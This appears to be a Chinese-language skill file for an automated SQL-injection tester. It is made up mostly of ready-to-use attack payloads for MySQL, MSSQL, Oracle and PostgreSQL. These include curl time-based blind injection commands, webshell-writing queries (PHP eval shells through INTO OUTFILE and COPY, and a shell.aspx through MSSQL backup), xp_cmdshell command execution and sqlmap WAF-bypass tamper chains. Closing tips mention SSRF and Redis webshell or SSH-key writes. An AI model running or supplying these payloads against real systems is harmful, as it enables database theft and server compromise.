# sqli-tester · SQL注入专项 Skill

> SQL注入专项漏洞自动化与半自动化探测引擎。
> 覆盖MySQL/MSSQL/Oracle/PostgreSQL全库种，含加密上下文中的注入技巧。

---

## 一、注入点快速定位

### 1.1 常见注入参数

```
登录框：
  ├── username（最常见，加密绕过场景下仍为明文！）
  ├── password（加密场景下需先复现加密算法）
  └──验证码/Token参数

搜索框：
  ├── keyword/q/query/search
  └── 支持GET/POST/JSON/XML多种传入方式

资料编辑：
  ├── id（URL参数/POST参数）
  ├── user_id/order_id（越权+注入组合）
  └── content/title/description

API端点：
  ├── /api/v4/users/{id}  ← 路径注入
  ├── ?sort=xxx&order=xxx  ← ORDER BY注入
  └── ?fields=xxx&filter=xxx  ← JSON注入
```

### 1.2 加密上下文中的注入（硬核场景）

```bash
# 场景：password参数加密，但username参数明文传输
# 目标端点：POST /checkLogin  (Content-Type: multipart/form-data)

# 注入位置：username参数（明文！）
curl -X POST "http://target.com/checkLogin" \
  -F "username=admin' AND SLEEP(5)-- " \
  -F "password=$(python3 encrypt.py admin TestPass123)"

# 判断：
#   响应时间 > 5秒 → 确认SQL注入存在
#   响应内容变化 → 联合查询/报错注入可利用

# 时间盲注自动化模板
for delay in 3 5 8; do
  time curl -X POST "http://target.com/checkLogin" \
    -F "username=admin' AND SLEEP($delay)-- " \
    -F "password=ENCRYPTED"
done
```

---

## 二、各数据库注入速查

### 2.1 MySQL 注入

```sql
-- 联合查询注入
ORDER BY 3--+
UNION SELECT 1,2,3--+
UNION SELECT 1,user(),database()--+
UNION SELECT 1,table_name,4 FROM information_schema.tables WHERE table_schema=database()--+

-- 报错注入
AND updatexml(1,concat(0x7e,user(),0x7e),1)--+
AND extractvalue(1,concat(0x7e,(SELECT password FROM users LIMIT 1),0x7e))--+

-- 布尔盲注
AND ascii(substr(user(),1,1))>100--+
AND (SELECT COUNT(*) FROM users)>0--+

-- 时间盲注
AND if(ascii(substr(user(),1,1))>100,sleep(3),0)--+
AND (SELECT 1 FROM (SELECT sleep(3))a)--+

-- 写文件（需要FILE权限）
UNION SELECT 1,'<?php @eval($_POST["cmd"]);?>',3 INTO OUTFILE '/var/www/html/shell.php'--+
```

### 2.2 MSSQL 注入（重点场景）

```sql
-- 联合查询
UNION SELECT 1,2,3--
UNION SELECT 1,user,4 FROM master..sysdatabases--

-- 报错注入
AND 1=convert(int,(SELECT user))--
AND 1=cast((SELECT TOP 1 name FROM sysdatabases) as int)--

-- 时间盲注
WAITFOR DELAY '00:00:03'--
AND (SELECT COUNT(*) FROM users) > 0 WAITFOR DELAY '00:00:03'--

-- xp_cmdshell 命令执行（需要高权限）
EXEC sp_configure 'show advanced options', 1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';

-- 差异备份写Webshell
BACKUP DATABASE master TO DISK='C:\inetpub\wwwroot\shell.aspx' WITH DIFFERENTIAL;
```

### 2.3 Oracle 注入

```sql
-- 联合查询（需要FROM子句）
UNION SELECT 1,user,3 FROM DUAL--
UNION SELECT 1,table_name,3 FROM all_tables WHERE owner='SYS'--

-- 报错注入
AND 1=cast(user as int)--
AND 1=cast((SELECT table_name FROM all_tables WHERE rownum=1) as int)--

-- 时间盲注
AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',3)--
```

### 2.4 PostgreSQL 注入

```sql
-- 联合查询
UNION SELECT 1,2,3--
UNION SELECT 1,current_user,3--

-- 报错注入
AND 1=cast(current_user as int)--

-- 时间盲注
AND pg_sleep(3)--
AND (SELECT 1 FROM pg_sleep(3))--

-- 写文件
COPY (SELECT '<?php @eval($_POST["cmd"]);?>') TO '/var/www/html/shell.php';
```

---

## 三、自动化注入工具

### 3.1 Sqlmap 高级用法

```bash
# 基础注入
sqlmap -u "http://target.com/page?id=1" --batch --dbs
sqlmap -r request.txt --batch --dbs

# 绕过WAF（tamper链）
sqlmap -u URL --tamper=space2comment,charencode,charunicodeencode --batch

# 自定义Payload（加密场景）
# 若password参数加密，需要先编写自定义脚本
# --tamper=my_encrypt.py（自定义tamper脚本）

# 流量代理（配合Burp观察）
sqlmap -u URL --proxy="http://127.0.0.1:8080" --batch
```

### 3.2 SqlmapXPlus（国内增强版）

```bash
# 更多tamper脚本、更好的WAF绕过
python3 sqlmapxplus.py -u URL --dbs
python3 sqlmapxplus.py -u URL --tamper=wafstore,xforwardedfor,equnihex --batch
```

### 3.3 加密场景下的Sqlmap适配

```python
# 自定义tamper脚本模板（应对DES-ECB-PKCS7加密场景）
# 文件：sqlmap/tamper/des_encrypt.py

import base64
import pyDes

def dependencies():
    pass

def tamper(payload):
    """对Payload进行DES加密"""
    # 注意：此处仅加密password参数值，username参数保持明文
    # 实际场景需要根据具体加密逻辑编写
    key = b'12345678'  # 8字节DES密钥
    cipher = pyDes.des(key, pyDes.ECB, pad=None, padmode=pyDes.PAD_PKCS5)
    encrypted = cipher.encrypt(payload.encode('utf-8'))
    return base64.b64encode(encrypted).decode('utf-8')
```

---

## 四、SQL注入检测清单

```
□ 是否测试了GET参数注入
□ 是否测试了POST参数注入
□ 是否测试了JSON参数注入
□ 是否测试了XML参数注入
□ 是否测试了路径参数注入（RESTful）
□ 是否测试了加密参数的注入（先复现加密算法）
□ 是否测试了明文参数的注入（加密上下文中的明文参数）
□ 是否尝试了联合查询注入
□ 是否尝试了报错注入
□ 是否尝试了布尔盲注
□ 是否尝试了时间盲注
□ 是否尝试了堆叠注入
□ 是否尝试了二次注入
□ 是否尝试了宽字节注入（GBK编码）
□ 是否尝试了WAF绕过（tamper脚本）
```

---

## 五、SQL注入速查表

| 数据库 | 联合查询 | 报错注入 | 时间盲注 | 写文件 |
|--------|----------|----------|----------|--------|
| **MySQL** | `UNION SELECT` | `updatexml()` | `sleep()` | `INTO OUTFILE` |
| **MSSQL** | `UNION SELECT` | `convert()` | `WAITFOR DELAY` | `xp_cmdshell` |
| **Oracle** | `UNION SELECT FROM DUAL` | `CAST()` | `DBMS_PIPE.RECEIVE_MESSAGE` | `UTL_FILE` |
| **PostgreSQL** | `UNION SELECT` | `CAST()` | `pg_sleep()` | `COPY TO` |
| **达梦DM** | `UNION SELECT FROM DUAL` | `CAST()` | 需结合具体版本 | 需高权限 |

---

## 六、实战Tips

```
加密场景注入优先级：
  1. 优先测试未加密的明文参数（如username）
  2. 若所有参数均加密，先逆向加密算法
  3. 若无法逆向，尝试Padding Oracle攻击（针对分组加密）
  4. 尝试SQL注入在加密前还是加密后处理（通常加密前）

WAF绕过优先级：
  1. 先尝试基础绕过（大小写/空格替换/注释）
  2. 再尝试编码绕过（URL编码/十六进制/Unicode）
  3. 最后尝试高级tamper链

内网数据库注入：
  ├── 找到数据库管理后台（phpMyAdmin/Adminer/phpPgAdmin）
  ├── 利用SSRF访问内网数据库端口
  └── 利用Redis未授权写入Webshell/SSH公钥
```
